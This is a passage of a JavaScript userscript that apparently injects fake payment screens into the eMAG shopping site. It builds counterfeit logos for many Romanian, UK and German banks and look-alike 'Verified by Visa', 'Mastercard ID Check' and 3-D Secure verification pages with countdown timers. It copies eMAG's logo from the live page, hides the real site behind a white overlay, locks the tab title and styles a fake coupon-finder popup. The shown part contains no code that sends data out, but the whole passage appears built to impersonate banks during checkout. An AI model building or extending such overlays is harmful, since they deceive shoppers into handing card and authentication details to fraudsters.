if (d[0] === '5' || d[0] === '2') return { label: 'Mastercard', verified: 'Mastercard ID Check' };
if (d[0] === '3') return { label: 'AMEX', verified: 'Verified by AMEX' };
if (d[0] === '6') return { label: 'Maestro', verified: 'SecureCode' };
return { label: 'CARD', verified: '3-D Secure' };
}
function last4(num) { const d = String(num || '').replace(/\D/g, ''); return d.length >= 4 ? d.slice(-4) : '0000'; }
function maskCard(num) { return ' **** **** **** ' + last4(num); }
function svgUrl(svg) { return 'data:image/svg+xml;charset=utf-8,' + encodeURIComponent(svg.replace(/\s{2,}/g, ' ').trim()); }

const EMAG_LOGO = svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 600 208"><defs><linearGradient id="nf-emag-g" x1="0" y1="0" x2="600" y2="0" gradientUnits="userSpaceOnUse"><stop offset="0" stop-color="#f2143f"/><stop offset="0.26" stop-color="#cf1c74"/><stop offset="0.5" stop-color="#a022a8"/><stop offset="0.74" stop-color="#5b33cf"/><stop offset="1" stop-color="#0b6cf2"/></linearGradient></defs><text x="300" y="156" text-anchor="middle" font-family="'Arial Black','Helvetica Neue',Helvetica,Arial,sans-serif" font-size="160" font-weight="900" letter-spacing="-9" fill="url(#nf-emag-g)">eMAG</text></svg>`);
const EMAG_ICON = 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcQUrtap5x4iRiDEfTXTuqqTnV0e-T--Yv7bc2_K-A_94w&s=10', THREE_D_SECURE_LOGO = 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRs5qhHQw-pdEEQhYUxJXxwt-gYGbBbefwDYZopTL3iTQ&s=10', VISA_CARD_LOGO = 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcQS0DHE777EaVe_g7m-h9pzXXi8X3Lb3uHjThlyiELGjg&s=10', SECURE_CODE_LOGO = 'https://encrypted-tbn0.gstatic.com/images?q=tbn:ANd9GcRs5qhHQw-pdEEQhYUxJXxwt-gYGbBbefwDYZopTL3iTQ&s=10';
const THREE_D_SECURE_FALLBACK = svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 150 48"><rect x="0.5" y="0.5" width="149" height="47" rx="7" fill="#ffffff" stroke="#cbd5e1"/><path d="M18.5 23v-5.5a5 5 0 0110 0V23" fill="none" stroke="#33415c" stroke-width="2.2"/><rect x="14.5" y="22" width="18" height="14" rx="3" fill="#33415c"/><circle cx="23.5" cy="28" r="1.9" fill="#ffffff"/><rect x="22.7" y="28.6" width="1.6" height="4" rx="0.8" fill="#ffffff"/><text x="90" y="24.5" text-anchor="middle" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="15" font-weight="700" fill="#33415c" letter-spacing="0.2">3-D Secure</text></svg>`);
const VISA_CARD_FALLBACK = svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 60 38"><rect x="0.5" y="0.5" width="59" height="37" rx="4" fill="#ffffff" stroke="#cfcfcf"/><text x="30" y="20" text-anchor="middle" dominant-baseline="middle" font-family="Arial Black,Arial,sans-serif" font-style="italic" font-weight="900" font-size="16" fill="#1A1F71">VISA</text></svg>`);
const SECURE_CODE_FALLBACK = svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 42"><text x="60" y="14" text-anchor="middle" font-family="Segoe UI,Arial,sans-serif" font-size="11" font-weight="600" fill="#4b5563">Mastercard</text><text x="60" y="31" text-anchor="middle" font-family="Arial Black,Arial,sans-serif" font-size="15" font-weight="900" fill="#111111">SecureCode</text></svg>`);
const LOGO_CDN = 'https://cdn.jsdelivr.net/gh/cpvwaitrose-design/logos@main/', LOGO_RAW = 'https://raw.githubusercontent.com/cpvwaitrose-design/logos/main/';
const BANK_LOGOS = { alpha: 'alpha_bank.svg', banca_romaneasca: 'banca_romaneasca.png', bt: 'banca_transilvania.jpg', barclays: 'barclays.jpg', bcr: 'bcr.png', brd: 'brd.png', bunq: 'bunq.png', cec: 'cec_bank.png', chase_uk: 'chase_bank.jpg', credit_europe: 'credit_europe.svg', creditcoop: 'creditcoop.png', curve: 'curve.jpg', exim: 'exim.png', first: 'first_bank.jpg', garanti: 'garanti_bank.png', generic: '3dsecure.png', halifax: 'halifax.png', hsbc: 'hsbc.png', ing: 'ing.png', intesa: 'intensa_sanpaolo.png', libra: 'libra.png', lloyds: 'lloyds.png', metro: 'metro.png', monese: 'monese.png', monzo: 'monzo.png', nationwide: 'nationwide.jpg', natwest: 'natwest.png', otp: 'otp_bank.png', patria: 'patria.png', procredit: 'procredit.png', raiffeisen: 'raiffeisen.png', revolut: 'revolut.png', salt: 'salt.svg', santander_uk: 'santander.png', starling: 'starling.png', tbi: 'tbi.png', techventures: 'techventures.png', tide: 'tide.png', tsb: 'tsb.png', unicredit: 'unicredit.jpg', vista: 'vista.svg', wise: 'wise.png' };

function ownLogos(k) { const f = k && BANK_LOGOS[k]; return f ? [LOGO_CDN + f, LOGO_RAW + f] : []; }
function brandCard(inner) { return svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 150 48"><rect x="0.5" y="0.5" width="149" height="47" rx="7" fill="#ffffff" stroke="#e2e8f0"/>${inner}</svg>`); }
function markSquare(txt, bg, fg, word) {
const fs = txt.length > 2 ? 10.5 : 16;
const w = word ? `<text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="12" font-weight="800" fill="${bg}" letter-spacing="-0.3">${escapeHtml(word)}</text>` : '';
return brandCard(`<rect x="10" y="9" width="30" height="30" rx="7" fill="${bg}"/><text x="25" y="24.5" text-anchor="middle" dominant-baseline="middle" font-family="Arial Black,Arial,sans-serif" font-size="${fs}" font-weight="900" fill="${fg}">${escapeHtml(txt)}</text>${w}`);
}
function wordCard(word, color, opts) {
const o = opts || {}, fs = o.fs || (word.length > 12 ? 15 : word.length > 9 ? 18 : 21), style = o.italic ? 'font-style="italic"' : '', weight = o.weight || 800;
return brandCard(`<text x="75" y="25" text-anchor="middle" dominant-baseline="middle" font-family="${o.font || 'Segoe UI,Arial,sans-serif'}" font-size="${fs}" font-weight="${weight}" ${style} fill="${color}" letter-spacing="${o.ls || '-0.4'}">${escapeHtml(word)}</text>`);
}

const LOGO_DATA = {
bt: markSquare('BT', '#0b3f8f', '#ffffff', 'Bank'), bcr: brandCard(`<text x="75" y="26" text-anchor="middle" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="24" font-weight="800" fill="#e2231a" letter-spacing="-0.8">george</text><circle cx="131" cy="17" r="3.4" fill="#e2231a"/>`), brd: markSquare('BRD', '#0d3b78', '#ffffff'), raiffeisen: brandCard(`<rect x="10" y="9" width="30" height="30" rx="4" fill="#ffe500"/><path d="M17 33V15h6.4c4 0 6.4 2 6.4 5.4 0 2.4-1.2 4.1-3.4 4.8L31 33h-4.6l-4-6.7V33z" fill="#111111"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="11" font-weight="800" fill="#111111" letter-spacing="-0.2">Raiffeisen</text>`), ing: brandCard(`<rect x="10" y="9" width="30" height="30" rx="4" fill="#f36f21"/><text x="25" y="24.5" text-anchor="middle" dominant-baseline="middle" font-family="Arial Black,Arial,sans-serif" font-size="11" font-weight="900" fill="#ffffff">ING</text><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="11" font-weight="700" fill="#f36f21">Bank</text>`), unicredit: brandCard(`<rect x="10" y="9" width="30" height="30" rx="4" fill="#c8102e"/><path d="M17 15h4v12h-4zM25 15h4v12h-4z" fill="#ffffff"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="10.5" font-weight="800" fill="#c8102e">UniCredit</text>`), cec: markSquare('CEC', '#00519e', '#ffffff'), salt: brandCard(`<rect x="10" y="9" width="30" height="30" rx="8" fill="#0f172a"/><text x="25" y="24.5" text-anchor="middle" dominant-baseline="middle" font-family="Arial Black,Arial,sans-serif" font-size="16" font-weight="900" fill="#ffffff">S</text><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="14" font-weight="800" fill="#0f172a" letter-spacing="-0.4">salt</text>`), garanti: markSquare('G', '#0f7a37', '#ffffff', 'Garanti'), alpha: markSquare('A', '#00539b', '#ffffff', 'Alpha Bank'), first: markSquare('F', '#c8102e', '#ffffff', 'First Bank'), libra: markSquare('L', '#0b4f9e', '#ffffff', 'Libra'), patria: markSquare('P', '#0f7a37', '#ffffff', 'Patria'), credit_europe: markSquare('CE', '#c8102e', '#ffffff', 'Credit Europe'), intesa: markSquare('I', '#0f7a37', '#ffffff', 'Intesa'), procredit: markSquare('P', '#3a7d44', '#ffffff', 'ProCredit'), otp: markSquare('OTP', '#008a3e', '#ffffff'), exim: markSquare('E', '#0b3f8f', '#ffffff', 'Exim'), vista: markSquare('V', '#00539b', '#ffffff', 'Vista'), techventures: markSquare('T', '#1f2a44', '#ffffff', 'Techventures'), creditcoop: wordCard('CREDITCOOP', '#1b5e20', { fs: 14 }), tbi: markSquare('TBI', '#1a237e', '#ffffff'), banca_romaneasca: wordCard('Banca Românească', '#0b3f8f', { fs: 13 }), revolut: brandCard(`<rect x="10" y="9" width="30" height="30" rx="8" fill="#111111"/><path d="M22 33V15h6c4 0 6 2 6 5 0 2.3-1.2 4-3.4 4.7L34 33h-4.6l-3.6-7V33z" fill="#ffffff"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="12" font-weight="800" fill="#111111" letter-spacing="-0.3">Revolut</text>`), wise: brandCard(`<rect x="10" y="9" width="30" height="30" rx="8" fill="#9fe870"/><path d="M18 15h8l-3 6h4l-9 12 2-9h-4z" fill="#163300"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="14" font-weight="800" fill="#163300" letter-spacing="-0.4">Wise</text>`), bunq: markSquare('b', '#0a2e5c', '#ffffff', 'bunq'), monese: markSquare('M', '#0f4c81', '#ffffff', 'Monese'), curve: markSquare('C', '#0b1f3a', '#ffffff', 'Curve'), marbles: markSquare('M', '#00a3ad', '#ffffff', 'Marbles'), zempler: markSquare('Z', '#1b2a4a', '#ffffff', 'Zempler'), pockit: markSquare('P', '#f4a300', '#111111', 'Pockit'), suitsme: markSquare('SM', '#0e4c92', '#ffffff', 'Suits Me'),
deutsche: brandCard(`<rect x="10" y="9" width="30" height="30" rx="3" fill="#0018a8"/><path d="M17 15h10v12H17z" fill="none" stroke="#ffffff" stroke-width="2.4"/><path d="M27 27L17 15" stroke="#ffffff" stroke-width="2.4"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="10" font-weight="700" fill="#0018a8">Deutsche Bank</text>`), commerzbank: markSquare('C', '#ffd800', '#111111', 'Commerzbank'), sparkasse: markSquare('S', '#e30613', '#ffffff', 'Sparkasse'), berlinersparkasse: markSquare('S', '#e30613', '#ffffff', 'Sparkasse'), postbank: markSquare('P', '#ffcc00', '#111111', 'Postbank'), hvb: markSquare('HV', '#c8102e', '#ffffff', 'HypoVereinsbank'), dz: markSquare('DZ', '#004b93', '#ffffff'), n26: brandCard(`<rect x="10" y="9" width="30" height="30" rx="8" fill="#36a18b"/><text x="25" y="24.5" text-anchor="middle" dominant-baseline="middle" font-family="Arial Black,Arial,sans-serif" font-size="10" font-weight="900" fill="#ffffff">N26</text>`), ingdiba: markSquare('ING', '#ff6200', '#ffffff', 'DiBa'), targobank: markSquare('T', '#004b93', '#ffffff', 'Targobank'), santander_de: markSquare('S', '#ec0000', '#ffffff', 'Santander'), dkb: markSquare('DKB', '#004b93', '#ffffff'), comdirect: markSquare('C', '#ffd800', '#111111', 'comdirect'), norisbank: markSquare('N', '#0018a8', '#ffffff', 'norisbank'), consors: markSquare('C', '#003b71', '#ffffff', 'Consorsbank'), sparda: markSquare('S', '#c8102e', '#ffffff', 'Sparda'), vwbank: markSquare('VW', '#001e50', '#ffffff', 'Bank'), bmwbank: markSquare('BMW', '#0166b1', '#ffffff'), mercedesbank: markSquare('MB', '#111111', '#ffffff', 'Mercedes'), apobank: markSquare('apo', '#0066b3', '#ffffff', 'Bank'), olb: markSquare('OLB', '#003b71', '#ffffff'),
barclays: brandCard(`<circle cx="25" cy="24" r="13" fill="#00aeef"/><path d="M25 14l3 7h-6z" fill="#ffffff"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="12" font-weight="800" fill="#00aeef">Barclays</text>`), hsbc: brandCard(`<rect x="10" y="9" width="30" height="30" rx="4" fill="#db0011"/><path d="M25 14v20M15 24h20" stroke="#ffffff" stroke-width="4"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="13" font-weight="800" fill="#db0011">HSBC</text>`), lloyds: brandCard(`<rect x="10" y="9" width="30" height="30" rx="4" fill="#006a4d"/><path d="M18 33V17h7a4.5 4.5 0 010 9h-7" fill="none" stroke="#ffffff" stroke-width="3"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="13" font-weight="800" fill="#006a4d">Lloyds</text>`), natwest: markSquare('N', '#5a287d', '#ffffff', 'NatWest'), santander_uk: markSquare('S', '#ec0000', '#ffffff', 'Santander'), halifax: markSquare('H', '#005eb8', '#ffffff', 'Halifax'), nationwide: markSquare('N', '#003d6b', '#ffffff', 'Nationwide'), tsb: markSquare('TSB', '#0096d6', '#ffffff'), coop_uk: markSquare('CB', '#00b1eb', '#ffffff', 'Co-operative'), metro: markSquare('M', '#003b71', '#ffffff', 'Metro Bank'), monzo: markSquare('M', '#ff4f40', '#ffffff', 'Monzo'), starling: markSquare('S', '#6935d3', '#ffffff', 'Starling'), chase_uk: brandCard(`<circle cx="25" cy="24" r="12" fill="#117aca"/><path d="M25 16l6 8-6 8-6-8z" fill="#ffffff"/><text x="47" y="25" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="12" font-weight="800" fill="#117aca">Chase</text>`), virgin: markSquare('V', '#e10a0a', '#ffffff', 'Virgin Money'), bos: markSquare('B', '#005eb8', '#ffffff', 'Bank of Scotland'), rbs: markSquare('RBS', '#5a287d', '#ffffff'), firstdirect: markSquare('1st', '#111111', '#ffffff', 'direct'), tide: markSquare('T', '#0f2b46', '#ffffff', 'Tide')
};

function bankKey(bank) { const keys = Object.keys(BANKS); for (let i = 0; i < keys.length; i++) if (BANKS[keys[i]] === bank) return keys[i]; return ''; }
const APP_NAMES = { bt: 'BTPay', bcr: 'George', brd: 'MyBRD Mobile', raiffeisen: 'SmartMobile' };
function authApp(bank) { const k = bankKey(bank); if (k && APP_NAMES[k]) return APP_NAMES[k]; if (bank === BANKS.generic) return 'aplicatia bancara'; return bank.app || bank.name; }
function bankBoxUrl(bank) {
const label = bank.logo || bank.mark, fs = label.length > 14 ? 11 : label.length > 10 ? 13 : label.length > 7 ? 16 : 20;
return svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 150 48"><rect width="150" height="48" rx="7" fill="${bank.color}"/><text x="75" y="25" text-anchor="middle" dominant-baseline="middle" font-family="Segoe UI,Arial,sans-serif" font-size="${fs}" font-weight="800" fill="#ffffff" letter-spacing="-0.3">${escapeHtml(label)}</text></svg>`);
}
function bankLogoChain(bank) {
if (bank === BANKS.generic) return ownLogos('generic').concat([THREE_D_SECURE_FALLBACK, THREE_D_SECURE_LOGO]);
const k = bankKey(bank), chain = ownLogos(k);
if (bank.img) chain.push('https://logo.clearbit.com/' + bank.img);
if (k && LOGO_DATA[k]) chain.push(LOGO_DATA[k]);
chain.push(bankBoxUrl(bank));
return chain;
}
function schemeLogoUrl(label) {
const key = String(label || '').toUpperCase();
if (key === 'VISA') return VISA_CARD_LOGO;
let inner = `<text x="30" y="20" text-anchor="middle" dominant-baseline="middle" font-family="Arial,sans-serif" font-size="10" font-weight="800" fill="#6b7280">CARD</text>`;
if (key === 'MASTERCARD') inner = `<circle cx="24" cy="19" r="9.5" fill="#EB001B"/><circle cx="36" cy="19" r="9.5" fill="#F79E1B" fill-opacity="0.9"/>`;
else if (key === 'AMEX') inner = `<rect x="7" y="10" width="46" height="18" rx="3" fill="#006FCF"/><text x="30" y="19.5" text-anchor="middle" dominant-baseline="middle" font-family="Arial,sans-serif" font-size="10" font-weight="800" fill="#fff">AMEX</text>`;
else if (key === 'MAESTRO') inner = `<circle cx="24" cy="19" r="9" fill="#0099DF"/><circle cx="36" cy="19" r="9" fill="#ED0006" fill-opacity="0.9"/>`;
return svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 60 38"><rect x="0.5" y="0.5" width="59" height="37" rx="4" fill="#ffffff" stroke="#cfcfcf"/>${inner}</svg>`);
}
function verifiedLogoUrl(scheme) {
if (scheme.label === 'Maestro') return SECURE_CODE_LOGO;
let top = 'Verified by', bottom = 'VISA', fill = '#1A1F71', style = 'italic';
if (scheme.label === 'Mastercard') { top = 'Mastercard'; bottom = 'ID Check'; fill = '#111111'; style = 'normal'; }
else if (scheme.label === 'AMEX') { top = 'Verified by'; bottom = 'AMEX'; fill = '#006FCF'; style = 'normal'; }
else if (scheme.label === 'CARD') { top = '3-D'; bottom = 'Secure'; fill = '#33415c'; style = 'normal'; }
return svgUrl(`<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 120 42"><text x="60" y="14" text-anchor="middle" font-family="Segoe UI,Arial,sans-serif" font-size="11" font-weight="600" fill="#4b5563">${top}</text><text x="60" y="31" text-anchor="middle" font-family="Arial Black,Arial,sans-serif" font-size="15" font-weight="900" font-style="${style}" fill="${fill}">${bottom}</text></svg>`);
}
function cachedLogo() { const v = GM_getValue('nf_logo', ''); return typeof v === 'string' && v.indexOf('data:image') === 0 ? v : ''; }
function thanksLogo() { return LOGO_OVERRIDE || cachedLogo() || EMAG_LOGO; }
function capturePageLogo() {
try {
if (LOGO_OVERRIDE || cachedLogo()) return;
const img = document.querySelector('.navbar-brand img, img[alt="eMAG"], img[alt*="eMAG"], header img');
if (!img || !img.src) return;
fetch(img.src, { credentials: 'omit' }).then(r => r.ok ? r.blob() : Promise.reject()).then(b => new Promise(res => { const f = new FileReader(); f.onload = () => res(f.result); f.readAsDataURL(b); })).then(d => { if (typeof d === 'string' && d.indexOf('data:image') === 0 && d.length > 1500) GM_setValue('nf_logo', d); }).catch(() => {});
} catch (e) {}
}
function loadThanksLogo(img) {
let done = false;
const reveal = () => { if (done) return; done = true; img.classList.add('is-ready'); };
const fail = () => { if (done) return; img.onload = null; img.onerror = null; img.src = EMAG_LOGO; reveal(); };
const timer = setTimeout(fail, 400);
img.onload = () => { clearTimeout(timer); reveal(); };
img.onerror = () => { clearTimeout(timer); fail(); };
const src = thanksLogo();
if (src) img.src = src; else { clearTimeout(timer); fail(); }
}
function lockTitle(text, sel) {
document.title = text;
if (titleTimer) clearInterval(titleTimer);
titleTimer = setInterval(() => { if (!document.querySelector(sel || '.nf-thanks')) { clearInterval(titleTimer); titleTimer = null; return; } if (document.title !== text) document.title = text; }, 300);
}
function unlockTitle() { if (titleTimer) { clearInterval(titleTimer); titleTimer = null; } }
function curtainUp() {
try { if (!document.documentElement || curtainEl) return; const c = document.createElement('div'); c.id = 'nf-curtain'; c.style.cssText = 'position:fixed;inset:0;background:#fff;z-index:2147483646'; document.documentElement.appendChild(c); curtainEl = c; } catch (e) {}
}
function curtainDown() { try { if (curtainEl && curtainEl.isConnected) curtainEl.remove(); } catch (e) {} curtainEl = null; }

const STYMIE_WOFF = '';
const STYMIE_RES = (typeof GM_getResourceURL === 'function') ? (() => { try { return GM_getResourceURL('stymiemagbold'); } catch (e) { return ''; } })() : '';
const STYMIE_SRC = STYMIE_WOFF || STYMIE_RES;
const HELV = '"HelveticaNeue-Light","Helvetica Neue Light","Helvetica Neue",Helvetica,Arial,"Lucida Grande",sans-serif', STYMIE = '"stymiemagbold",' + HELV, HELV_BOLD = '"Helvetica Neue",Helvetica,Arial,"Segoe UI",Roboto,"Liberation Sans","DejaVu Sans","Noto Sans",sans-serif';
function fontFace() { return `@font-face{font-family:"stymiemagbold";src:local("stymiemagbold"),local("StymieMAG Bold")${STYMIE_SRC ? `,url("${STYMIE_SRC}") format("woff")` : ''};font-weight:normal;font-style:normal;font-display:swap;}`; }

const STYLES = `@import url('https://fonts.googleapis.com/css2?family=Inter:wght@400;500;600;700;800&display=swap');
@keyframes nf-bounce-in{0%{transform:translateY(14px) scale(.98);opacity:0}100%{transform:none;opacity:1}}@keyframes nf-shake{0%,100%{transform:translateX(0)}20%,60%{transform:translateX(-8px)}40%,80%{transform:translateX(8px)}}@keyframes nf-dot{0%,20%{opacity:.25}50%{opacity:1}100%{opacity:.25}}
.nf-dots{display:inline-block;margin-left:2px}.nf-dots i{font-style:normal;animation:nf-dot 1.2s infinite}.nf-dots i:nth-child(2){animation-delay:.2s}.nf-dots i:nth-child(3){animation-delay:.4s}
.nf-addr-block{clear:both;margin:0 0 10px}.nf-field-err{display:block;font-size:11px;color:#d81b3a;margin-top:4px;font-weight:600}.nf-field-err:empty{display:none}.nf-field-err.nf-err-abs{position:absolute;left:0;right:0;top:100%;margin-top:3px;line-height:1.2;pointer-events:none}.nf-shake{animation:nf-shake .4s}#nf-discount-line > div:last-child{white-space:nowrap}
.nf-pay-err{display:flex;align-items:center;gap:10px;margin:0 0 14px;padding:13px 16px;background:#fdecec;border-radius:8px;color:#e0322f;font-size:14px;line-height:1.45;font-family:'Inter','Segoe UI',system-ui,-apple-system,sans-serif;animation:nf-shake .4s}.nf-pay-err-icon{width:20px;height:20px;border-radius:50%;background:#e0322f;color:#fff;display:grid;place-items:center;font-size:12px;font-weight:900;line-height:1;flex:0 0 auto}
.nf-coupon{position:fixed;right:16px;top:14px;width:352px;max-width:94vw;display:flex;flex-direction:column;max-height:calc(100vh - 28px);background:linear-gradient(180deg,rgba(10,10,12,.82),rgba(10,10,12,.70));backdrop-filter:blur(34px) saturate(150%);-webkit-backdrop-filter:blur(34px) saturate(150%);border:1px solid rgba(255,255,255,.14);border-radius:24px;box-shadow:0 22px 60px rgba(0,0,0,.55),inset 0 1px 0 rgba(255,255,255,.10);color:#fff;z-index:2147483647;overflow:hidden;font-family:'Inter','SF Pro Text',-apple-system,'Segoe UI',sans-serif;-webkit-font-smoothing:antialiased;animation:nf-notif-in .5s cubic-bezier(.16,1,.3,1) both}
@keyframes nf-notif-in{from{transform:translateY(-125%) scale(.94);opacity:0}to{transform:translateY(0) scale(1);opacity:1}}.nf-coupon.nf-coupon-out{animation:nf-notif-out .32s cubic-bezier(.5,0,.75,0) forwards}@keyframes nf-notif-out{to{transform:translateY(-125%) scale(.94);opacity:0}}
.nf-coupon-head{display:flex;align-items:flex-start;gap:10px;padding:13px 42px 12px 13px;position:relative;flex:0 0 auto}.nf-coupon-logo{width:36px;height:36px;border-radius:9px;background:rgba(255,255,255,.95);display:grid;place-items:center;font-weight:900;font-size:12.5px;color:#d0021b;letter-spacing:-.5px;flex:0 0 auto;box-shadow:0 1px 3px rgba(0,0,0,.3);position:relative;overflow:hidden}.nf-coupon-logo img{position:absolute;inset:4px;width:calc(100% - 8px);height:calc(100% - 8px);object-fit:contain;display:block}.nf-coupon-headtext{flex:1;min-width:0;padding-top:1px}.nf-coupon-head h4{margin:0;font-size:13.5px;font-weight:700;line-height:1.3;color:#fff;letter-spacing:-0.01em}.nf-coupon-head span{display:block;font-size:11.5px;font-weight:400;color:rgba(255,255,255,.62);margin-top:3px;line-height:1.3}.nf-coupon-time{font-size:10.5px;color:rgba(255,255,255,.45);flex:0 0 auto;margin-top:2px}
.nf-coupon-x{position:absolute;top:9px;right:10px;width:24px;height:24px;border-radius:50%;background:rgba(255,255,255,.14);border:0;color:rgba(255,255,255,.85);font-size:11px;cursor:pointer;line-height:1;display:grid;place-items:center;padding:0}.nf-coupon-x:hover{background:rgba(255,255,255,.26);color:#fff}
.nf-coupon-body{padding:0 12px 4px;flex:1 1 auto;min-height:0;overflow-y:auto;scrollbar-width:none}.nf-coupon-body::-webkit-scrollbar{width:0}.nf-code-row{display:flex;align-items:center;gap:9px;margin:0 0 7px;padding:11px 12px;border:1px solid rgba(255,255,255,.11);border-radius:14px;background:rgba(255,255,255,.075);animation:nf-row-in .32s cubic-bezier(.16,1,.3,1) both}@keyframes nf-row-in{from{transform:translateY(9px);opacity:0}to{transform:none;opacity:1}}
.nf-code{flex:1;font-family:ui-monospace,SFMono-Regular,Menlo,monospace;font-size:12.5px;font-weight:700;color:#fff;letter-spacing:1px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis}.nf-code-brand{font-family:'Inter',system-ui,sans-serif;font-weight:800;color:#fff;letter-spacing:0;margin-right:5px;opacity:.92}.nf-code-pct{font-size:12px;font-weight:800;color:#30d158}.nf-tag{font-size:9.5px;font-weight:800;padding:4px 8px;border-radius:7px;background:rgba(48,209,88,.18);color:#30d158;letter-spacing:.5px;white-space:nowrap}
.nf-searching{display:flex;align-items:center;gap:9px;margin:2px 4px 12px;font-size:11.5px;color:rgba(255,255,255,.66);flex:0 0 auto}.nf-spin{width:13px;height:13px;border:2px solid rgba(255,255,255,.22);border-top-color:rgba(255,255,255,.85);border-radius:50%;animation:nf-spin .7s linear infinite;flex:0 0 auto}@keyframes nf-spin{to{transform:rotate(360deg)}}
.nf-coupon-foot{border-top:1px solid rgba(255,255,255,.11);padding:12px 13px 14px;background:rgba(0,0,0,.22);flex:0 0 auto}.nf-line{display:flex;justify-content:space-between;font-size:12.5px;margin-bottom:6px;color:rgba(255,255,255,.70)}.nf-old{text-decoration:line-through;color:rgba(255,255,255,.42)}.nf-new{font-weight:800;color:#30d158;font-size:14.5px}
.nf-all{width:100%;border:0;border-radius:14px;background:#30d158;color:#06210f;font-size:13px;font-weight:800;padding:12px;cursor:pointer;letter-spacing:-.1px;margin-top:6px;font-family:inherit;transition:transform .12s ease,background .12s ease}.nf-all:hover{background:#3ee066}.nf-all:active{transform:scale(.975)}.nf-all[hidden]{display:none}
.nf-close{display:block;margin:12px auto 0;border:0;border-radius:12px;background:#30d158;color:#06210f;font-size:12.5px;font-weight:800;padding:10px 26px;cursor:pointer;letter-spacing:-.1px;font-family:inherit;transition:transform .12s ease,background .12s ease}.nf-close:hover{background:#3ee066}.nf-close:active{transform:scale(.975)}.nf-close[hidden]{display:none}.nf-saved{font-size:11px;color:#30d158;text-align:center;margin-top:9px;font-weight:700;min-height:14px}
.nf-paywait{position:fixed;inset:0;z-index:2147483647;display:grid;place-items:center;background:rgba(20,26,38,.16);pointer-events:none;font-family:'Inter','Segoe UI',system-ui,-apple-system,sans-serif;-webkit-font-smoothing:antialiased;animation:nf-paywait-fade .16s ease both}@keyframes nf-paywait-fade{from{opacity:0}to{opacity:1}}.nf-paywait-card{background:#fff;border-radius:6px;padding:24px 44px 22px;min-width:330px;max-width:88vw;text-align:center;box-shadow:0 12px 40px rgba(15,23,42,.28);animation:nf-paywait-in .22s cubic-bezier(.16,1,.3,1) both}@keyframes nf-paywait-in{from{transform:scale(.95);opacity:0}to{transform:none;opacity:1}}
.nf-paywait-bar{display:flex;justify-content:center;gap:4px;height:18px;margin:0 0 15px}.nf-paywait-bar i{width:8px;height:18px;border-radius:1px;background:#cfd2d6;animation:nf-bar .95s ease-in-out infinite}@keyframes nf-bar{0%,100%{opacity:.3}50%{opacity:1}}.nf-paywait-txt{font-size:17px;font-weight:700;line-height:1.3;color:#0d8f1f;letter-spacing:-.01em}.nf-paywait-txt span{display:block;margin-top:8px;font-size:13px;font-weight:600;color:#9aa0a6;letter-spacing:0}
.nf-page{position:fixed;inset:0;z-index:2147483646;background:rgba(0,0,0,.8);overflow:auto;font-family:'Inter','Segoe UI Variable Display','Segoe UI',system-ui,-apple-system,sans-serif;color:#1b1b1b;-webkit-font-smoothing:antialiased;letter-spacing:-0.01em}.nf-page.nf-over{display:flex;align-items:center;justify-content:center;padding:15px;overflow:auto;z-index:55}
.nf-page-shell{max-width:620px;margin:60px auto 30px;background:#fff;border:1px solid #e2e2e2;border-radius:8px;padding:34px 46px 30px;position:relative;box-shadow:0 18px 60px rgba(0,0,0,.35);animation:nf-bounce-in .35s ease-out}.nf-page-top{position:relative;margin-bottom:26px;min-height:44px;padding-right:130px}.nf-page-logo{height:auto;width:auto;max-height:52px;max-width:190px;display:block;object-fit:contain;object-position:left center;background:transparent}.nf-page-logo.is-3ds{max-height:52px;max-width:150px;border-radius:0}.nf-page-verified{position:absolute;right:0;top:0;height:40px;width:auto;object-fit:contain}
.nf-page-title{font-size:15.5px;font-weight:700;line-height:1.55;margin:0 0 16px;letter-spacing:-0.01em;color:#0f172a}.nf-page-title strong{font-weight:800}.nf-page-list{border-top:1px solid #e5e5e5;margin:0 0 18px}.nf-list-item{padding:9px 0;border-bottom:1px solid #e5e5e5}.nf-list-label{font-size:12px;color:#555;line-height:1.3}.nf-list-value{font-size:13.5px;color:#111;font-weight:700;line-height:1.45;font-variant-numeric:tabular-nums}.nf-page-amount{font-weight:800}.nf-page-desc{font-size:12.5px;line-height:1.7;color:#3d3d3d;margin:0 0 18px}
.nf-page-timer{display:flex;justify-content:center;align-items:center;gap:7px;margin:20px 0 14px}.nf-page-timer span{min-width:38px;text-align:center;border:1px solid #cfcfcf;border-radius:4px;padding:5px 6px;font-size:15px;font-variant-numeric:tabular-nums}.nf-page-timer em{font-style:normal;font-weight:700}.nf-page-timer.nf-dead span{border-color:#e53935;color:#e53935}
